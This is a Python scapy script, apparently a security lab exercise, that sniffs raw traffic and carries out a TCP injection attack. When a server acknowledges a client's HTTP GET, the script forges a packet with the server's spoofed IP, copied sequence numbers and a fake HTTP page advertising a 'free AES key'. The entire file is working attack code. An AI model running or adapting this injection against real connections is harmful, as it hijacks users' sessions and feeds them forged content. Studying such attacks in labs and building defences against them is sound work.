from scapy.all import send, conf, L3RawSocket
from scapy.all import TCP,IP,Ether,Raw
import socket
import struct
import random

def tcp_flags_to_str(f):
    # bit -> name mapping (CWR..FIN)
    mapping = (
        (0x80, "CWR"),
        (0x40, "ECE"),
        (0x20, "URG"),
        (0x10, "ACK"),
        (0x08, "PSH"),
        (0x04, "RST"),
        (0x02, "SYN"),
        (0x01, "FIN"),
    )
    return ",".join(name for bit, name in mapping if f & bit) or "NONE"

# Use this function to send packets
def inject_pkt(pkt):
    conf.L3socket=L3RawSocket
    send(pkt)

def handle_pkt(pkt):
    #Parse ethernet header 
    eth_header=pkt[:14]
    eth = struct.unpack('!6s6sH', eth_header)
    eth_proto = socket.ntohs(eth[2])

    #Parse IP header
    if eth_proto == 8: #check for IPv4 packet
        ip_header = pkt[14:34] #ethernet header is 14 bytes
        iph = struct.unpack('!BBHHHBBH4s4s', ip_header)

        version_ihl = iph[0]
        ihl = version_ihl & 0xF
        ihl_bytes = ihl * 4
        protocol = iph[6]
        
        src_ip = socket.inet_ntoa(iph[8])
        dst_ip = socket.inet_ntoa(iph[9])

        #We want to look for ACK from the server following an HTTP GET request from client
        if src_ip == '3.87.34.204' and protocol == 6:
            transport_offset = 14 + ihl_bytes
            # Need at least 20 bytes for TCP header
            if len(pkt) >= transport_offset + 20:
                tcp_header = pkt[transport_offset:transport_offset+20]
                # TCP header format: srcport,dstport,seq,ack,dataoff+reserved,flags,window,checksum,urgptr
                src_port, dst_port, seq, ack, doff_reserved, flags, window, checksum, urgptr = struct.unpack('!HHLLBBHHH', tcp_header)
                flags_str = tcp_flags_to_str(flags)

            print(f"{src_ip} → {dst_ip} {src_port} -> {dst_port} SEQ={seq} ACK={ack} FLAGS={flags_str}")
            if flags_str == "ACK": #inject after server makes ack for GET request
                #print("ACK recieved from server")
                
                #Craft payload
                http_payload_hex = "485454502f312e3120323030204f4b0d0a436f6e74656e742d4c656e6774683a203333350d0a436f6e74656e742d547970653a20746578742f68746d6c3b20636861727365743d5554462d380d0a5365727665723a2043616464790d0a446174653a205468752c203330204f637420323032352030323a33363a343420474d540d0a0d0a3C68746D6C3E0A3C686561643E0A20203C7469746C653E4672656520414553204B65792047656E657261746F72213C2F7469746C653E0A3C2F686561643E0A3C626F64793E0A3C6831207374796C653D226D617267696E2D626F74746F6D3A20307078223E4672656520414553204B65792047656E657261746F72213C2F68313E0A3C7370616E207374796C653D22666F6E742D73697A653A203525223E446566696E6974656C79206E6F742072756E20627920746865204E53412E3C2F7370616E3E3C62722F3E0A3C62722F3E0A3C62722F3E0A596F7572203C693E667265653C2F693E204145532D323536206B65793A203C623E346436313637363936333230353736663732363437333361323035333731373536353631366436393733363832303466373337333639363637323631363736353C2F623E3C62722F3E0A3C2F626F64793E0A3C2F68746D6C3E"
                http_payload = bytes.fromhex(http_payload_hex)
            
                pkt = IP(
                    src="3.87.34.204", 
                    dst=dst_ip 
                ) / TCP(
                    sport=80,
                    dport=dst_port,
                    seq = seq,
                    ack = ack,
                    flags = "PA",
                    window=window,
                ) / Raw(
                    http_payload
                )           
                pkt.show2()
                inject_pkt(pkt)  

def main():
    s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, 0x0300)
    while True:
        pkt = s.recv(0xffff)
        handle_pkt(pkt)

if __name__=='__main__':
    main()